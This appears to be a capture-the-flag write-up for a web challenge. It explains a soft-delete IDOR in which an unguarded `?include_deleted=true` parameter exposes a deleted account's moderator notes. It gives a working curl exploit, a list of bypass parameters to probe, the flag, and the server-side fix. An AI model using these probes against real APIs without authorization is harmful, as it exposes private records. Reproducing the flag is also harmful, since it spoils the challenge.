# boro-senpai 3 · web · 200 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{th@nk_y0u_y0u_d!d_w3ll_!_l0v3_y0U<3}`

## Challenge

> ———— was an actress. A public figure. Then one day, she wasn't. Her AobaNet account — gone. Her name — scrubbed. The internet forgot she existed. But the internet doesn't actually delete things. Prove she existed.

**Remote:** `https://5l24ruh9miuo.boroctf.com/`

No handout files distributed — pure black-box web challenge.

The flavour text is a direct reference to *Rascal Does Not Dream of Bunny Girl Senpai* (Seishun Buta Yarou): Mai Sakurajima is an actress who suffers from "Adolescence Syndrome" and becomes invisible/unnoticed by the general public. The redacted name in the prompt is hers.

## Recon

Browsing the challenge site reveals a social-media-style platform called **AobaNet**. The home page (`home.html`) lists active users. A known-active user (e.g. `prof-nodoka`) is accessible at:

```
GET /api/user/prof-nodoka        → 200 JSON with full profile
```

Attempting the obvious target:

```
GET /api/user/mai-sakurajima     → 404 Not Found
```

The account is gone from public search — but the description says "the internet doesn't actually delete things." Standard triage: check whether the API accepts any parameters that might surface deleted records.

The parameter `include_deleted=true` is a common soft-delete bypass in REST APIs. Testing it:

```
GET /api/user/mai-sakurajima?include_deleted=true   → 200 JSON
```

The response returns the full record, including a `mod_notes` field that is not exposed on the public profile:

```json
{
  "status": "deleted",
  "username": "mai-sakurajima",
  "display_name": "___ / ___",
  "mod_notes": "Soft-deleted 2013-09-01 03:17 JST. Account holder flagged for
    adolescence syndrome — subject ceased to be perceived by public observers.
    Deletion requested by management (ref: ticket #AN-20130901-004).
    Data preserved under internal policy §4.2(c). Do not surface in public search.
    Mod review pending. -- boroCTF{th@nk_y0u_y0u_d!d_w3ll_!_l0v3_y0U<3}",
  ...
}
```

The flag is embedded in the moderator-only `mod_notes` field.

## Vulnerability / key insight

Two independent weaknesses combine here:

**1. Soft-delete IDOR via unguarded query parameter.**
Many APIs implement "soft deletion" — rather than removing a row from the database, they set a `deleted_at` timestamp and filter it out of normal queries. When a server-side boolean like `include_deleted` (or `show_deleted`, `with_deleted`, `status=all`, etc.) is accepted without any role or permission check, any unauthenticated caller can pass it and recover "deleted" records. This is an **Insecure Direct Object Reference (IDOR)**: the object (the user record) exists, and the only protection is a client-controlled parameter — not a server-side authz gate.

**2. Sensitive data in a privileged field returned without access control.**
Even if the primary record were hidden, the `mod_notes` field contains internal moderation notes (with the flag) that should never be returned to a public caller. Returning moderator-only fields to anyone who can reach the endpoint is a **Sensitive Data Exposure** (CWE-200).

**General lesson:** when an API 404s on a resource that "should" exist, always probe soft-delete bypass parameters before assuming the data is gone. Common ones: `?include_deleted=true`, `?deleted=1`, `?status=deleted`, `?all=true`. And always check whether the response on bypass leaks fields that were never intended to be public.

## Exploitation

The full exploit is a single `curl` call, with Python inline to parse and extract the flag:

```bash
#!/usr/bin/env bash
# boro-senpai 3 — AobaNet soft-delete IDOR.
# /api/user/<username> serves JSON; active users have "status":"active".
# The deleted actress (Mai Sakurajima, Aobuta) returns 404 normally, but the
# server still retains the record and exposes it via ?include_deleted=true.
# The flag is in the moderator notes field of the soft-deleted account.
set -euo pipefail
BASE="https://5l24ruh9miuo.boroctf.com"
UA='Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'
curl -s -A "$UA" --max-time 20 \
  "$BASE/api/user/mai-sakurajima?include_deleted=true" \
  | python3 -c 'import sys,json,re; d=json.load(sys.stdin); print(re.search(r"boroCTF\{[^}]*\}", d["mod_notes"]).group(0))'
```

Step-by-step:
1. `GET /api/user/mai-sakurajima?include_deleted=true` — the server skips the deletion filter and returns the full record.
2. Parse the JSON response.
3. Pull `d["mod_notes"]` — the moderator-internal field containing the flag.
4. Regex-extract `boroCTF{...}` and print.

No authentication, no session cookie, no brute force required.

## Flag & lesson

`boroCTF{th@nk_y0u_y0u_d!d_w3ll_!_l0v3_y0U<3}`

**Why it worked:** the server performed soft deletion (setting `deleted_at`) but exposed a `?include_deleted=true` bypass with zero authorization check. The `mod_notes` field was then returned verbatim to any caller, leaking internal moderation data. The fix is two-fold: (1) gate `include_deleted` behind a server-side role check (moderator/admin only); (2) strip privileged fields like `mod_notes` from any response sent to an unauthenticated or unprivileged caller.

**Takeaway for testers:** on any API that 404s on a "deleted" resource, try `?include_deleted=true` (and its variants) before concluding the data is gone. If the API relents, enumerate every field in the response — soft-delete bypasses often reveal fields that were never meant to be public.
